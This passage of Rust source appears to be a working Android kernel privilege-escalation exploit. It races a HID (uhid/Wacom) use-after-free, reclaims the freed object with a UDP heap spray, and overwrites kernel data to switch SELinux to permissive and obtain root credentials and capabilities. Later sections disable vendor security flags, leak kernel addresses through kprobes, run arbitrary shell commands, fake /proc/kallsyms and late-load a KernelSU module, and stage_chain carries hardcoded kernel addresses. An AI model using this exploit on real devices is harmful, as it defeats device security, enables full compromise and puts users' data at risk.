        std::thread::sleep(Duration::from_millis(3));
        let _ = trace::wr("tracing_on", "0");
        let recs = trace::scan();
        let got = recs
            .iter()
            .filter(|r| r.pid == me && r.call_site == af_site && r.req == 8192)
            .last()
            .map(|r| r.ptr);
        match got {
            Some(a) if a == x_ptr => {
                placed = true;
                break;
            }
            Some(a) => {
                x_ptr = a;
                xpayload = mkx(a);
            }
            None => {}
        }
    }
    if !placed {
        sl!("X placement failed");
        return false;
    }
    sl!("X placed at {x_ptr:#x} canary={canary_ptr:#x}");

    // Freeze reader: park every CONTACTMAX GET up to 4.8 s; answer only
    // after the reclaim is verified.
    let release = Arc::new(AtomicBool::new(false));
    let stop_reader = Arc::new(AtomicBool::new(false));
    let (get_tx, get_rx) = mpsc::channel::<()>();
    if let Ok(mut rfd) = pen.f.try_clone() {
        use std::io::{Read as _, Write as _};
        let release = release.clone();
        let stop_reader = stop_reader.clone();
        let tx = get_tx.clone();
        std::thread::spawn(move || {
            let mut buf = vec![0u8; 4380];
            loop {
                if stop_reader.load(Ordering::Relaxed) {
                    break;
                }
                match rfd.read(&mut buf) {
                    Ok(n) if n >= 4 => {
                        let kind = u32::from_le_bytes(buf[0..4].try_into().unwrap());
                        match kind {
                            uhid::UHID_GET_REPORT => {
                                let id = u32::from_le_bytes(buf[4..8].try_into().unwrap());
                                if !release.load(Ordering::Relaxed) {
                                    let _ = tx.send(());
                                    let dl = Instant::now() + Duration::from_millis(4800);
                                    while !release.load(Ordering::Relaxed) && Instant::now() < dl {
                                        std::thread::sleep(Duration::from_millis(1));
                                    }
                                }
                                if !release.load(Ordering::Relaxed) {
                                    continue;
                                }
                                let mut ev = Event::zeroed(uhid::UHID_GET_REPORT_REPLY);
                                ev.put_u32(4, id);
                                ev.put_u16(8, 0);
                                ev.put_u16(10, 3);
                                ev.buf[12] = buf.get(8).copied().unwrap_or(0);
                                let _ = rfd.write_all(&ev.buf);
                            }
                            uhid::UHID_SET_REPORT => {
                                let id = u32::from_le_bytes(buf[4..8].try_into().unwrap());
                                let mut ev = Event::zeroed(uhid::UHID_SET_REPORT_REPLY);
                                ev.put_u32(4, id);
                                ev.put_u16(8, 0);
                                let _ = rfd.write_all(&ev.buf);
                            }
                            _ => {}
                        }
                    }
                    Ok(_) => std::thread::sleep(Duration::from_millis(1)),
                    Err(_) => {
                        if stop_reader.load(Ordering::Relaxed) {
                            break;
                        }
                        std::thread::sleep(Duration::from_millis(1));
                    }
                }
            }
        });
    }

    // Trigger the mode-change work.
    let mut trep = [0u8; 32];
    trep[0] = 16;
    trep[31] = 0x00;
    let _ = pad.send(&Event::input2(&trep));
    match get_rx.recv_timeout(Duration::from_millis(3000)) {
        Ok(()) => sl!("frozen t_freeze={}ms", t_all.elapsed().as_millis()),
        Err(_) => {
            sl!("no CONTACTMAX GET; parking");
            loop {
                std::thread::sleep(Duration::from_secs(60));
            }
        }
    }

    // UDP loopback channels: main on cpu0 plus one pinned thread per helper
    // core (a free on cpu k is only reclaimable from cpu k).
    struct Aux(std::net::UdpSocket, std::net::SocketAddr);
    let mut udp_main: Vec<(std::net::UdpSocket, std::net::SocketAddr, std::net::UdpSocket)> = Vec::new();
    for _ in 0..16 {
        if let (Ok(rx2), Ok(tx2)) = (
            std::net::UdpSocket::bind(("127.0.0.1", 0)),
            std::net::UdpSocket::bind(("127.0.0.1", 0)),
        ) {
            tune_udp(&rx2);
            tune_udp(&tx2);
            let _ = rx2.set_nonblocking(true);
            let _ = tx2.set_nonblocking(true);
            let dst = rx2.local_addr().unwrap();
            udp_main.push((tx2, dst, rx2));
        }
    }
    let go = Arc::new(AtomicBool::new(false));
    let stop = Arc::new(AtomicBool::new(false));
    let round_no = Arc::new(std::sync::atomic::AtomicU32::new(0));
    let (tid_tx, tid_rx) = mpsc::channel::<u32>();
    let udp_body: Vec<u8> = {
        let w = crate::fake::build_w(0, x_ptr, slide);
        let end = (0x2c + 1500).min(w.len());
        w[0x2c..end].to_vec()
    };
    let mut aux = Vec::new();
    for cpu in 1..8usize {
        let (rx2, tx2) = match (
            std::net::UdpSocket::bind(("127.0.0.1", 0)),
            std::net::UdpSocket::bind(("127.0.0.1", 0)),
        ) {
            (Ok(r), Ok(t)) => (r, t),
            _ => continue,
        };
        tune_udp(&rx2);
        tune_udp(&tx2);
        let _ = rx2.set_nonblocking(true);
        let _ = tx2.set_nonblocking(true);
        let chan = Aux(tx2, rx2.local_addr().unwrap());
        let _ = rx2;
        let (go, stop, rn, tid_tx) = (go.clone(), stop.clone(), round_no.clone(), tid_tx.clone());
        let body = udp_body.clone();
        aux.push(std::thread::spawn(move || {
            let tid = unsafe { syscall(178, 0i64, 0, 0, 0, 0, 0) } as u32;
            let _ = tid_tx.send(tid);
            pin_cpu(cpu);
            while !go.load(Ordering::Relaxed) {
                std::thread::sleep(Duration::from_millis(1));
            }
            let mut last = 0u32;
            while !stop.load(Ordering::Relaxed) {
                let cur = rn.load(Ordering::Relaxed);
                if cur != last {
                    last = cur;
                    for _ in 0..48 {
                        if chan.0.send_to(&body, chan.1).is_err() {
                            break;
                        }
                    }
                }
                std::thread::sleep(Duration::from_millis(1));
            }
            std::mem::forget(chan);
        }));
    }
    drop(tid_tx);
    let mut spray_tids: Vec<u32> = vec![me];
    for _ in 0..aux.len() {
        if let Ok(t) = tid_rx.recv_timeout(Duration::from_millis(20)) {
            spray_tids.push(t);
        }
    }
    sl!("channels main={} aux={}", udp_main.len(), aux.len());

    // Destroy T and start the bounded spray schedule inside the park window.
    trace::reset();
    let _ = trace::wr("tracing_on", "1");
    let _ = tdev.send(&uhid::Event::zeroed(uhid::UHID_DESTROY));
    // Keep the fd (reference default): the devres kfree then lands in the
    // uhid teardown worker and interleaves with the first spray burst,
    // instead of racing a pile of close()-path allocations.
    let _tdev_keep = tdev;
    go.store(true, Ordering::Relaxed);
    let p3 = Instant::now();
    let schedule_ms: [u64; 24] = [
        0, 4, 12, 25, 50, 90, 150, 240, 380, 560, 800, 1100, 1500, 2000, 2600, 3200, 3800,
        4200, 4400, 4600, 4800, 5000, 5200, 5400,
    ];
    let mut recs: Vec<trace::Rec> = Vec::new();
    let mut freed: Option<(usize, u64, u32)> = None;
    let mut verified = false;
    let mut sprayed_total = 0usize;
    let mut round_idx = 0u32;
    for (si, &due) in schedule_ms.iter().enumerate() {
        if si > 0 && p3.elapsed() >= Duration::from_millis(3900) {
            break;
        }
        let e = p3.elapsed().as_millis() as u64;
        if due > e {
            std::thread::sleep(Duration::from_millis(due - e));
        }
        round_idx += 1;
        round_no.store(round_idx, Ordering::Relaxed);
        let per = 4000 / udp_main.len().max(1);
        let mut sprayed = 0usize;
        for (tx2, dst, rx2) in &udp_main {
            for _ in 0..per {
                if tx2.send_to(&udp_body, dst).is_ok() {
                    sprayed += 1;
                } else {
                    break;
                }
            }
            let _ = rx2;
        }
        std::thread::sleep(Duration::from_millis(1));
        sprayed_total += sprayed;
        recs.extend(trace::scan());
        for r in recs.iter() {
            if r.req == 0 && r.alloc == 0 && wac_set.contains(&r.ptr) {
                if freed.map_or(true, |(_, p, _)| p != r.ptr) {
                    sl!("wacom_free ptr={:#x} cpu={} pid={}", r.ptr, r.cpu, r.pid);
                }
                freed = Some((r.cpu, r.ptr, r.pid));
            }
        }
        let hit = recs.iter().find(|r| {
            r.req > 0
                && spray_tids.contains(&r.pid)
                && r.call_site == skb_site
                && wac_set.contains(&r.ptr)
                && freed.map_or(false, |(_, p, _)| p == r.ptr)
        });
        if let Some(h) = hit {
            sl!(
                "round={round_idx} sprayed={sprayed_total} hit=(alloc={:#x} pid={} cpu={} ptr={:#x}) freed={:x?}",
                h.alloc, h.pid, h.cpu, h.ptr, freed.map(|(c, p, _)| (c, p))
            );
            verified = true;
            break;
        }
        sl!("round={round_idx} sprayed={sprayed_total} freed={:x?}", freed.map(|(c, p, _)| (c, p)));
    }
    stop.store(true, Ordering::Relaxed);
    let _ = trace::wr("tracing_on", "0");
    if !verified {
        sl!("reclaim not verified; parking (fail-stop)");
        loop {
            std::thread::sleep(Duration::from_secs(60));
        }
    }

    // Phase 4: let parse(H) finish and the fake-wacom parse run, then send
    // the pen report through N's reroute and check the canary.
    release.store(true, Ordering::Relaxed);
    sl!("release t_spray={}ms", t_all.elapsed().as_millis());
    let p4: u64 = std::env::var("P3_PHASE4_MS")
        .ok()
        .and_then(|v| v.parse().ok())
        .unwrap_or(120);
    std::thread::sleep(Duration::from_millis(p4));
    sl!("post-release {p4}ms survived");
    let mut nrep = [0u8; 32];
    nrep[0] = 16;
    nrep[1] = 0x01; // bit0 -> pen reroute
    if let Some((_, data)) = &plan {
        nrep[2..2 + data.len()].copy_from_slice(data);
    } else {
        nrep[2] = 0x41;
        nrep[3] = 0x42;
    }
    if plan.is_some() {
        // Pre-zero N's uhid input buffer with a large all-zero report so
        // field reads past the 7-byte payload land on zeros, not stale
        // bytes.  Then keep report->size small (P3_WRSIZE) so hid-core
        // skips its short-report memset path entirely.
        let mut z = [0u8; 64];
        z[0] = 16;
        let _ = n.send(&Event::input2(&z));
        std::thread::sleep(Duration::from_millis(20));
    }
    // parse(H) may still be running when the first report arrives; the
    // kernel then drops it silently (shared->pen == NULL).  Resend the
    // same bytes until the selinux byte lands (idempotent three targets).
    let mut landed = false;
    for attempt in 0..5 {
        if plan.is_some() {
            sl!("plan report sending attempt={attempt}");
        }
        let src = n.send(&Event::input2(&nrep));
        if plan.is_some() {
            sl!("plan report send rc={:?}", src.as_ref().map(|_| ()).map_err(|e| e.to_string()));
        }
        std::thread::sleep(Duration::from_millis(40));
        let enf = std::fs::read_to_string("/sys/fs/selinux/enforce").unwrap_or_default();
        if enf.trim() == "0" {
            landed = true;
            break;
        }
    }
    let land_ok = landed || std::env::var("P3_NO_LAND_CHECK").is_ok();
    if plan.is_some() && !land_ok {
        sl!("plan report never landed; parking (fail-stop)");
        loop {
            std::thread::sleep(Duration::from_secs(60));
        }
    }
    sl!("plan landed={landed} (gate_ok={land_ok})");
    if plan.is_some() {
        let enf = std::fs::read_to_string("/sys/fs/selinux/enforce").unwrap_or_default();
        sl!("plan write sent; enforce={}", enf.trim());
        if let Ok(st) = std::fs::read_to_string("/proc/self/status") {
            for l in st.lines() {
                if l.starts_with("Uid:") || l.starts_with("CapEff") || l.starts_with("CapPrm") {
                    sl!("{}", l);
                }
            }
        }
        if std::env::var("P3_CAPSET").ok().as_deref() == Some("1") {
            let mut perm = 0u64;
            if let Ok(st) = std::fs::read_to_string("/proc/self/status") {
                for l in st.lines() {
                    if let Some(rest) = l.strip_prefix("CapPrm:") {
                        perm = u64::from_str_radix(rest.trim(), 16).unwrap_or(0);
                    }
                }
            }
            sl!("capset cap_prim_read={perm:#x}");
            if perm != 0 {
                #[repr(C)]
                struct Hdr {
                    version: u32,
                    pid: i32,
                }
                #[repr(C)]
                #[derive(Clone, Copy)]
                struct Data {
                    effective: u32,
                    permitted: u32,
                    inheritable: u32,
                }
                let hdr = Hdr { version: 0x2008_0522, pid: 0 };
                let mut d = [Data { effective: 0, permitted: 0, inheritable: 0 }; 2];
                d[0] = Data { effective: perm as u32, permitted: perm as u32, inheritable: 0 };
                d[1] = Data {
                    effective: (perm >> 32) as u32,
                    permitted: (perm >> 32) as u32,
                    inheritable: 0,
                };
                let rc = unsafe { syscall(91, &hdr as *const _ as i64, d.as_ptr() as i64, 0i64) };
                sl!("capset rc={rc}");
            }
        }
        if std::env::var("P3_POSTDIAG").ok().as_deref() == Some("1") {
            for p in [
                "/sys/kernel/bsp_security/def_on",
                "/sys/kernel/bsp_security/khs_num",
                "/sys/kernel/bsp_security/unlocked",
                "/sys/kernel/bsp_security/insko_dfd_on",
                "/sys/kernel/bsp_security/em_authed",
                "/sys/kernel/bsp_security/rem_authed",
                "/sys/kernel/bsp_security/vroot_authed",
                "/sys/kernel/bsp_security/compile_mode",
                "/sys/module/hooks_defend/sections/.data",
                "/sys/module/hooks_defend/sections/.text",
                "/sys/module/vr/sections/.data",
                "/sys/module/vr/sections/.text",
                "/proc/sys/kernel/kptr_restrict",
            ] {
                match std::fs::read_to_string(p) {
                    Ok(v) => sl!("diag {p} = {}", v.trim()),
                    Err(e) => sl!("diag {p} err={e}"),
                }
            }
        }
        if std::env::var("P3_GATELEAK").ok().as_deref() == Some("1") {
            let kp = "/sys/kernel/tracing/kprobe_events";
            let _ = std::fs::write(kp, "-:kprobes/g99490\n");
            let _ = std::fs::write(kp, "-:g99490\n");
            // One probe, two fetches: the kobj leak plus the gate word at
            // kobj - 0x1068 + 0x308 (relative, so no address is needed).
            let evdir = "/sys/kernel/tracing/events/kprobes/g99490";
            if !std::path::Path::new(evdir).exists() {
                let wr = std::fs::write(
                    kp,
                    "p:g99490 module_sect_read kobj=$arg2:x64 phle=-3424($arg2):x64\n",
                );
                sl!("gateleak kprobe wr={:?}", wr.as_ref().map(|_| ()).map_err(|e| e.to_string()));
            } else {
                sl!("gateleak reuse existing probe");
            }
            let _ = std::fs::write(
                "/sys/kernel/tracing/events/kprobes/g99490/filter",
                format!("common_pid == {}\n", std::process::id()),
            );
            let _ = std::fs::write("/sys/kernel/tracing/events/kprobes/g99490/enable", "1\n");
            let _ = std::fs::write("/sys/kernel/tracing/trace", "");
            let _ = std::fs::write("/sys/kernel/tracing/tracing_on", "1\n");
            let _ = std::fs::read_to_string("/sys/module/hooks_defend/sections/.data");
            let mut kobj = 0u64;
            let mut phle_orig = 0u64;
            for _ in 0..8 {
                std::thread::sleep(Duration::from_millis(12));
                let _ = std::fs::write("/sys/kernel/tracing/tracing_on", "0\n");
                let txt = std::fs::read_to_string("/sys/kernel/tracing/trace").unwrap_or_default();
                let val = |line: &str, key: &str| -> u64 {
                    match line.find(key) {
                        Some(pos) => {
                            let raw: String = line[pos + key.len()..]
                                .chars()
                                .take_while(|c| c.is_ascii_alphanumeric())
                                .collect();
                            u64::from_str_radix(raw.trim_start_matches("0x"), 16).unwrap_or(0)
                        }
                        None => 0,
                    }
                };
                for line in txt.lines().filter(|l| l.contains("g99490")) {
                    let k = val(line, "kobj=");
                    let q = val(line, "phle=");
                    if k != 0 {
                        kobj = k;
                    }
                    if q != 0 {
                        phle_orig = q;
                    }
                }
                if kobj != 0 && phle_orig != 0 {
                    break;
                }
                let _ = std::fs::write("/sys/kernel/tracing/tracing_on", "1\n");
            }
            let _ = std::fs::write("/sys/kernel/tracing/tracing_on", "0\n");
            let _ = std::fs::write("/sys/kernel/tracing/events/kprobes/g99490/enable", "0\n");
            if phle_orig != 0 {
                if let Ok(p) = std::env::var("P3_PHLEORIG_OUT") {
                    let _ = std::fs::write(p, format!("{phle_orig:#x}"));
                }
                sl!("gateleak phle_orig={phle_orig:#x}");
            } else {
                sl!("gateleak phle_orig unreadable");
            }
            let _ = std::fs::write(kp, "-:g99490\n");
            if kobj != 0 {
                let data = kobj.wrapping_sub(0x68).wrapping_sub(0x1000);
                let phle = data + 0x308;
                if let Ok(p) = std::env::var("P3_PHLE_OUT") {
                    let _ = std::fs::write(p, format!("{phle:#x}"));
                }
                sl!("gateleak kobj={kobj:#x} data={data:#x} phle={phle:#x} t_gate={}ms", t_all.elapsed().as_millis());
            } else {
                sl!("gateleak no kprobe record");
            }
        }
        if std::env::var("P3_AUTHBITS").ok().as_deref() == Some("1") {
            for n in ["rem_authed", "em_authed", "vroot_authed", "unlocked"] {
                let p = format!("/sys/kernel/bsp_security/{n}");
                match std::fs::OpenOptions::new().write(true).open(&p) {
                    Ok(mut f) => {
                        use std::io::Write as _;
                        match f.write_all(b"1") {
                            Ok(()) => sl!("auth {n} wr ok"),
                            Err(e) => sl!("auth {n} wr: {e}"),
                        }
                    }
                    Err(e) => sl!("auth {n} open: {e}"),
                }
            }
        }
        if let Ok(list) = std::env::var("P3_CAT") {
            for p in list.split(',').map(str::trim).filter(|s| !s.is_empty()) {
                match std::fs::read_to_string(p) {
                    Ok(v) => sl!("cat {p} = {}", v.trim()),
                    Err(e) => sl!("cat {p} err={e}"),
                }
            }
        }
        if let Ok(cmd) = std::env::var("P3_EXEC") {
            sl!("exec: {cmd}");
            let rc = std::process::Command::new("/system/bin/sh")
                .arg("-c")
                .arg(&cmd)
                .status();
            sl!("exec rc={rc:?}");
            let live = std::fs::read_to_string("/proc/modules")
                .map(|m| m.contains("kernelsu"))
                .unwrap_or(false);
            sl!("exec kernelsu_live={live}");
        }
        if std::env::var("P3_DMESG").ok().as_deref() == Some("1") {
            if let Ok(o) = std::process::Command::new("/system/bin/dmesg").arg("-t").output() {
                let t = String::from_utf8_lossy(&o.stdout);
                let lines: Vec<&str> = t.lines().rev().take(12).collect();
                for l in lines.iter().rev() {
                    sl!("dmesg| {l}");
                }
            }
        }
        if landed {
            const MANAGERS: [&str; 7] = [
                "me.weishu.kernelsu",
                "com.sukisu.ultra",
                "com.sukisu.nova",
                "com.rifsxd.ksunext",
                "com.resukisu.resukisu",
                "me.yuki.fina",
                "org.rouyashiki.yukisu",
            ];
            let pkg_sel: Option<String> = std::env::var("P3_KSUD_APK")
                .ok()
                .or_else(|| std::env::var("P3_MANAGER_PKG").ok())
                .or_else(|| {
                    let mut found = None;
                    for m in MANAGERS {
                        if let Ok(o) = std::process::Command::new("/system/bin/sh")
                            .arg("-c")
                            .arg(format!("pm path {m} 2>/dev/null | head -1"))
                            .output()
                        {
                            if !String::from_utf8_lossy(&o.stdout).trim().is_empty() {
                                found = Some(m.to_string());
                                break;
                            }
                        }
                    }
                    found
                });
            if let Some(pkg) = pkg_sel {
                sl!("manager pkg={pkg}");
                let _ = std::fs::write("/data/local/tmp/ksud_pkg", &pkg);
                // In place: the manager's extracted lib dir is executable.
                let hint = "/data/local/tmp/ksud_path";
                let mut inplace: Option<String> = None;
                if let Ok(o) = std::process::Command::new("/system/bin/sh")
                    .arg("-c")
                    .arg(format!("pm path {pkg} 2>/dev/null | head -1 | cut -d: -f2"))
                    .output()
                {
                    let apk = String::from_utf8_lossy(&o.stdout).trim().to_string();
                    if !apk.is_empty() {
                        if let Some(dir) = std::path::Path::new(&apk).parent().map(|q| q.join("lib/arm64")) {
                            if let Ok(rd) = std::fs::read_dir(&dir) {
                                for e in rd.flatten() {
                                    let q = e.path();
                                    if q.extension().map(|x| x == "so").unwrap_or(false) {
                                        if let Ok(b) = std::fs::read(&q) {
                                            if b.windows(4).any(|w| w == b"uapi") {
                                                inplace = Some(q.to_string_lossy().into_owned());
                                                break;
                                            }
                                        }
                                    }
                                }
                            }
                        }
                    }
                }
                if let Some(q) = &inplace {
                    let _ = std::fs::write(hint, q);
                    sl!("ksud inplace={q}");
                }
                // Extract the manager's own ksud at runtime (no pre-placed
                // patched copy): first arm64 lib that contains the late-load
                // machinery.
                let cache = std::env::var("P3_KSUD_CACHE")
                    .unwrap_or_else(|_| "/data/local/tmp/ksud_cur.so".into());
                let cache_ok = std::fs::read(&cache)
                    .map(|b| b.windows(4).any(|w| w == b"uapi"))
                    .unwrap_or(false);
                let need = inplace.is_none()
                    && (std::env::var("P3_KSUD_REFRESH").ok().as_deref() == Some("1") || !cache_ok);
                if need {
                    let script = format!(
                        "set -e; A=$(pm path {pkg} 2>/dev/null | head -1 | cut -d: -f2);                          [ -n \"$A\" ];                          for f in $(unzip -l \"$A\" 2>/dev/null | awk '{{print $4}}' | grep -E '^lib/arm64-v8a/.*\\.so$'); do                            if unzip -p \"$A\" \"$f\" 2>/dev/null | grep -aq 'uapi'; then                              unzip -p \"$A\" \"$f\" > {cache}; chmod 755 {cache}; echo GOT $f; exit 0; fi;                          done; exit 1"
                    );
                    match std::process::Command::new("/system/bin/sh")
                        .arg("-c")
                        .arg(&script)
                        .output()
                    {
                        Ok(o) => {
                            let out = String::from_utf8_lossy(&o.stdout).trim().to_string();
                            sl!("ksud extract rc={:?} {out}", o.status.code());
                        }
                        Err(e) => sl!("ksud extract exec: {e}"),
                    }
                } else if inplace.is_some() {
                    sl!("ksud inplace ready");
                } else {
                    sl!("ksud cache hit {cache}");
                }
            }
        }
        if landed
            && (std::env::var("P3_KSUD_LATE").is_ok()
                || std::env::var("P3_KSUD_APK").is_ok()
                || std::env::var("P3_MANAGER_PKG").is_ok()
                || std::env::var("P3_AUTO_MANAGER").is_ok())
        {
            // Present the kernel's own symbol table (link + this boot's slide)
            // as /proc/kallsyms inside a private mount namespace, so the
            // late-load resolver sees real addresses despite the ROM mask.
            let live = "/data/local/tmp/ksyms_live.txt";
            let src_txt: Option<String> = std::env::var("P3_KSYMS_RAW")
                .ok()
                .and_then(|q| std::fs::read_to_string(q).ok())
                .or_else(|| Some(String::from_utf8_lossy(KSYMS_EMBED).into_owned()));
            match src_txt {
                Some(txt) => {
                    let slide = std::env::var("P3_SLIDE_NUM")
                        .ok()
                        .and_then(|v| u64::from_str_radix(v.trim().trim_start_matches("0x"), 16).ok())
                        .or_else(trace::current_slide)
                        .unwrap_or(0);
                    let mut out = String::with_capacity(txt.len() + txt.len() / 4);
                    for line in txt.lines() {
                        let mut it = line.split_whitespace();
                        if let (Some(a), Some(n)) = (it.next(), it.next()) {
                            if let Ok(v) = u64::from_str_radix(a, 16) {
                                out.push_str(&format!("{:016x} T {}\n", v.wrapping_add(slide), n));
                            }
                        }
                    }
                    match std::fs::write(live, out) {
                        Ok(()) => sl!("ksyms live file written"),
                        Err(e) => sl!("ksyms write: {e}"),
                    }
                }
                None => sl!("ksyms source missing"),
            }
            let _ = std::fs::write("/data/local/tmp/kptr_restrict_", "2");
            unsafe {
                let rc = syscall(97i64, 0x20000i64, 0i64, 0i64, 0i64, 0i64, 0i64); // unshare(CLONE_NEWNS)
                sl!("unshare rc={rc}");
                let none: *const u8 = std::ptr::null();
                let root = b"/\0".as_ptr();
                let rc2 = syscall(40i64, none as i64, root as i64, none as i64, 0x4000i64 | 0x40000i64, none as i64);
                sl!("mount private rc={rc2}");
                let src = std::ffi::CString::new(live).unwrap();
                let tgt = std::ffi::CString::new("/proc/kallsyms").unwrap();
                let rc3 = syscall(40i64, src.as_ptr() as i64, tgt.as_ptr() as i64, none as i64, 0x1000i64, none as i64);
                sl!("bind kallsyms rc={rc3}");
                // The stock ksud write("/proc/sys/kernel/kptr_restrict","1") is
                // refused by the ROM; give it a writable dummy in this namespace.
                let _ = std::fs::write("/data/local/tmp/kptr_dummy", "2");
                let kd = std::ffi::CString::new("/data/local/tmp/kptr_dummy").unwrap();
                let kt = std::ffi::CString::new("/proc/sys/kernel/kptr_restrict").unwrap();
                let rc4 = syscall(40i64, kd.as_ptr() as i64, kt.as_ptr() as i64, none as i64, 0x1000i64, none as i64);
                sl!("bind kptr dummy rc={rc4}");
                if let Ok(f) = std::fs::File::open("/proc/kallsyms") {
                    use std::io::BufRead as _;
                    if let Some(Ok(l)) = std::io::BufReader::new(f).lines().next() {
                        sl!("kallsyms probe: {l}");
                    }
                }
            }
        }
        let want_ksud = std::env::var("P3_KSUD_LATE").is_ok()
            || std::env::var("P3_KSUD_APK").is_ok()
            || std::env::var("P3_MANAGER_PKG").is_ok()
            || std::env::var("P3_AUTO_MANAGER").is_ok();
        let already = std::fs::read_to_string("/proc/modules")
            .map(|m| m.contains("kernelsu"))
            .unwrap_or(false);
        if want_ksud && already {
            sl!("ksud skip: kernelsu already live");
        }
        let ksud_path = if want_ksud {
            std::env::var("P3_KSUD_LATE")
                .ok()
                .or_else(|| {
                    std::fs::read_to_string("/data/local/tmp/ksud_path")
                        .ok()
                        .map(|v| v.trim().to_string())
                })
                .filter(|p| std::path::Path::new(p).exists())
                .or_else(|| {
                    std::env::var("P3_KSUD_CACHE")
                        .ok()
                        .filter(|p| std::path::Path::new(p).exists())
                })
        } else {
            None
        };
        if let Some(ksud) = ksud_path {
            if !already {
            // Manager-side late-load: ksud extracts its own kernelsu.ko and
            // bootstraps load_module via kallsyms/BTF, so no local binding
            // or finit_module call is needed.  Runs with the raced creds.
            let pkg = std::env::var("P3_KSUD_PKG")
                .ok()
                .or_else(|| {
                    std::fs::read_to_string("/data/local/tmp/ksud_pkg")
                        .ok()
                        .map(|v| v.trim().to_string())
                })
                .unwrap_or_else(|| "com.sukisu.nova".into());
            let is_live = || {
                std::fs::read_to_string("/proc/modules")
                    .map(|m| m.contains("kernelsu"))
                    .unwrap_or(false)
            };
            let mut live = false;
            for variant in 0..2 {
                if live {
                    break;
                }
                let mut cmd = std::process::Command::new(&ksud);
                if variant == 0 {
                    cmd.args(["late-load", "--allow-shell", "--package-name", &pkg]);
                } else {
                    cmd.args(["late-load"]);
                }
                match cmd.output() {
                    Ok(o) => {
                        let txt = String::from_utf8_lossy(&o.stdout);
                        let err = String::from_utf8_lossy(&o.stderr);
                        sl!("ksud_late v{variant} rc={:?} pkg={pkg}", o.status.code());
                        for l in txt.lines().chain(err.lines()).rev().take(4).collect::<Vec<_>>().iter().rev() {
                            sl!("ksud| {l}");
                        }
                    }
                    Err(e) => sl!("ksud_late v{variant} exec: {e}"),
                }
                for _ in 0..20 {
                    if is_live() {
                        live = true;
                        break;
                    }
                    std::thread::sleep(Duration::from_millis(60));
                }
            }
            sl!("ksud_late kernelsu_live={live}");
            }
        }
        let finit_wanted = std::env::var("P3_FINIT").ok();
        #[allow(unused_assignments)]
        let mut finit_ok = false;
        if let Some(ko) = finit_wanted.as_deref() {
            let syms = std::env::var("P3_FINIT_SYMS").unwrap_or_else(|_| "/data/local/tmp/ksu_syms.txt".into());
            let args = std::env::var("P3_FINIT_ARGS").unwrap_or_else(|_| "allow_shell=1".into());
            let sl_now = std::env::var("P3_SLIDE_NUM")
                .ok()
                .and_then(|v| u64::from_str_radix(v.trim().trim_start_matches("0x"), 16).ok())
                .or_else(trace::current_slide)
                .unwrap_or(0);
            finit_ok = crate::finit::finit_bound(sl_now, ko, &syms, &args);
            sl!("finit_ok={finit_ok}");
        }
        match std::env::var("P3_WVERIFY").ok().as_deref() {
            Some("1") => {
                if enf.trim() == "0" {
                    sl!("PLAN WRITE CONFIRMED (enforcing=0)");
                    return true;
                }
                sl!("PLAN WRITE NOT LANDED");
                return false;
            }
            Some("3") => {
                let st = std::fs::read_to_string("/proc/self/status").unwrap_or_default();
                let uid0 = st.lines().find(|l| l.starts_with("Uid:")).map_or(false, |l| {
                    l.split_whitespace().skip(1).all(|v| v == "0")
                });
                if enf.trim() == "0" && uid0 {
                    sl!("PLAN WRITE CONFIRMED (enforcing=0 uid=0)");
                    return true;
                }
                sl!("PLAN WRITE NOT LANDED (enforcing={} uid0={uid0})", enf.trim());
                return false;
            }
            Some("2") => {
                let st = std::fs::read_to_string("/proc/self/status").unwrap_or_default();
                let uid0 = st.lines().find(|l| l.starts_with("Uid:")).map_or(false, |l| {
                    l.split_whitespace().skip(1).all(|v| v == "0")
                });
                let capeff = st
                    .lines()
                    .find(|l| l.starts_with("CapEff:"))
                    .map(|l| l.split_whitespace().nth(1).unwrap_or("0").to_string())
                    .unwrap_or_default();
                if uid0 && capeff.trim_end_matches('0') != "" {
                    sl!("PLAN WRITE CONFIRMED (uid=0 cap_eff={capeff})");
                    return true;
                }
                sl!("PLAN WRITE NOT LANDED (uid0={uid0} cap_eff={capeff})");
                return false;
            }
            _ => return true,
        }
    }
    let mut b = [0u8; 128];
    match crx.recv(&mut b) {
        Ok(nbytes) => {
            sl!("canary recv n={nbytes} first16={:02x?}", &b[..16.min(nbytes)]);
            if nbytes >= 8 && b[0] == 0x41 && b[4] == 0x42 {
                sl!("BENIGN WRITE CONFIRMED");
                return true;
            }
        }
        Err(e) => sl!("canary recv: {e}"),
    }
    sl!("canary unchanged");
    false
}

/// One-shot chain, two race sessions:
///   S1 (fresh process, measures its own slide): selinux -> Permissive,
///      cred ids + caps (+NHLE zero), capset, kprobe .data leak (phle).
///   S2 (slide rides along): PHLE zero + cred ids/caps + bset full, then
///      per-process kallsyms view and the manager's late-load.
pub fn stage_chain() -> bool {
    fn env_or(k: &str, d: &str) -> String {
        std::env::var(k).unwrap_or_else(|_| d.into())
    }
    let sel = env_or("CHAIN_SELINUX", "0xffffffc08290e6c8");
    let vr = env_or("CHAIN_VR", "0xffffffc08281cbe8");
    let nhle = env_or("CHAIN_NHLE", "0xffffffc082708018");
    let _ksud = env_or("CHAIN_KSUD", "/data/local/tmp/ksud_patched.so");
    let _kraw = env_or("CHAIN_KSYMS", "/data/local/tmp/ksyms_raw.txt");
    let deadline_fast: u64 = env_or("CHAIN_SESSION_S", "2").parse().unwrap_or(2);
    // The loader session also carries the two late-load variants; give it
    // headroom or a slow manager turns success into a false failure.
    let deadline_load: u64 = env_or("CHAIN_SESSION_S3", "12").parse().unwrap_or(12);
    let slide_f = "/data/local/tmp/chain_slide.txt";
    let phle_f = "/data/local/tmp/chain_phle.txt";
    let phle_orig_f = "/data/local/tmp/chain_phle_orig.txt";
    let _ = std::fs::remove_file(slide_f);
    let _ = std::fs::remove_file(phle_f);
    let _ = std::fs::remove_file(phle_orig_f);

    let run = |name: &str, secs: u64, envs: &[(String, String)]| -> Option<i32> {
        let mut c = std::process::Command::new("/proc/self/exe");
        c.arg("workrace");
        for (k, v) in envs {
            c.env(k, v);
        }
        let mut child = match c.spawn() {
            Ok(ch) => ch,
            Err(e) => {
                sl!("chain {name}: spawn failed: {e}");
                return None;
            }
        };
        let t0 = std::time::Instant::now();
        loop {
            match child.try_wait() {
                Ok(Some(st)) => return Some(st.code().unwrap_or(-1)),
                Ok(None) => {
                    if t0.elapsed().as_secs() >= secs {
                        sl!("chain {name}: deadline {secs}s hit; parked, reboot to recover");
                        std::mem::forget(child);
                        return None;
                    }
                    std::thread::sleep(Duration::from_millis(50));
                }
                Err(e) => {
                    sl!("chain {name}: wait error: {e}");
                    return None;
                }
            }
        }
    };
    let ev = |pairs: &[(&str, &str)]| -> Vec<(String, String)> {
